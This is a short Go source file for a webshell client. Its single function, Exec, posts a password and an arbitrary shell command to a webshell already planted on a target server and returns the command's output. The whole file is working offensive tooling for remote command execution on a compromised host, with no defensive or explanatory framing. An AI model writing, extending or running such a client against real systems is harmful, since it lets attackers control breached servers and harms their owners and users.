package webshellclient

import (
	"io"
	"net/http"
	"net/url"
	"strings"
)

// Exec posts one command to a deployed webshell over the pass/cmd form.
func Exec(target, password, cmdParam, command string) (string, error) {
	if strings.TrimSpace(cmdParam) == "" {
		cmdParam = "cmd"
	}
	form := url.Values{}
	form.Set("pass", password)
	form.Set(cmdParam, command)
	req, err := http.NewRequest(http.MethodPost, target, strings.NewReader(form.Encode()))
	if err != nil {
		return "", err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	out, err := io.ReadAll(resp.Body)
	return string(out), err
}
